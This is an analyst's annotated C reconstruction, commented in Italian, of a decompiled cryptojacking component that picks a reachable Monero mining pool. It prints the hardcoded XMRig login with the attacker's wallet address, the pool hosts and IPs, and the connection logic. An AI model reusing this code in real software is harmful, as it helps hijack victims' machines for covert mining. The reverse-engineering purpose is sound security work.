/*
 * chooseServer1: scelta del pool Monero raggiungibile
 *
 * Ricostruzione leggibile dal dump Ghidra: NON è il sorgente originale e non è
 * pensata per essere compilata. Nomi e commenti sono dell'analista.
 * Dump grezzo: ../decompiled/5c96cf20bbbd5084_chooseServer1_x64.c
 */

#define TIMEOUT_S 10

static const char *LOGIN =
    "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"login\",\"params\":{"
    "\"login\":\"48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD\","
    "\"pass\":\"x\",\"agent\":\"XMRig/5.4.0 (Linux x86_64) libuv/1.43.0 gcc/11.2.0\","
    "\"algo\":[\"rx/0\"]}}\n";

/* FUN_004002a2 */
static bool reply_is_valid(const char *buf, size_t len)
{
    if (len < 10 || strlen(buf) != len || buf[len - 1] != '\n')
        return false;
    return strstr(buf, "\"jsonrpc\":") && strstr(buf, "\"id\":1") &&
           strstr(buf, "\"status\":\"OK\"") && strstr(buf, "\"algo\":\"rx/0\"");
}

/* FUN_0040035a */
static bool try_login(const char *host, const char *port)
{
    struct addrinfo hints = { .ai_socktype = SOCK_STREAM, .ai_protocol = IPPROTO_TCP };
    struct addrinfo *list;

    alarm(TIMEOUT_S);                       /* limita la risoluzione DNS */
    int rc = getaddrinfo(host, port, &hints, &list);
    alarm(0);
    if (rc != 0)
        return false;

    for (struct addrinfo *a = list; a; a = a->ai_next) {   /* solo IPv4 e IPv6 */
        int s = socket(a->ai_family, a->ai_socktype, a->ai_protocol);
        if (s == -1)
            continue;

        /* connect non bloccante, attesa massima TIMEOUT_S; su errore passa
         * all'indirizzo successivo (se select/getsockopt falliscono: exit(22)) */
        if (!connect_with_timeout(s, a, TIMEOUT_S))
            continue;
        set_send_and_recv_timeout(s, TIMEOUT_S);

        if (!send_all(s, LOGIN, strlen(LOGIN))) {
            close(s);
            continue;
        }

        char buf[2048] = {0};
        size_t got = 0;
        ssize_t n = 0;
        do {                                 /* legge fino al primo '\n' */
            if (got >= 2040 || (n = recv(s, buf + got, 2040 - got, 0)) <= 0)
                break;
            got += n;
        } while (!strchr(buf, '\n'));
        close(s);

        if (n >= 0 && reply_is_valid(buf, got)) {
            freeaddrinfo(list);
            return true;
        }
    }
    freeaddrinfo(list);
    return false;
}

/* FUN_00400868: ogni tentativo gira in un processo figlio */
static bool try_in_child(const char *host, const char *port)
{
    pid_t pid = fork();
    if (pid == -1) {
        perror("fork failed:");
        exit(2);
    }
    if (pid == 0)
        exit(try_login(host, port) ? 0 : 2);

    int status;
    wait(&status);
    return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}

/* FUN_004008ff */
int main(void)
{
    static const char *POOLS[][2] = {
        { "pool.supportxmr.com", "80" },
        { "141.94.96.195",       "80" },
        { "141.94.96.71",        "80" },
        { "141.94.96.144",       "80" },
    };

    for (int i = 0; i < 4; i++) {
        if (try_in_child(POOLS[i][0], POOLS[i][1])) {
            printf("%s:%s\n", POOLS[i][0], POOLS[i][1]);
            return 0;
        }
    }
    puts("127.0.0.1:4444");                  /* nessun pool raggiungibile */
    return 0;
}
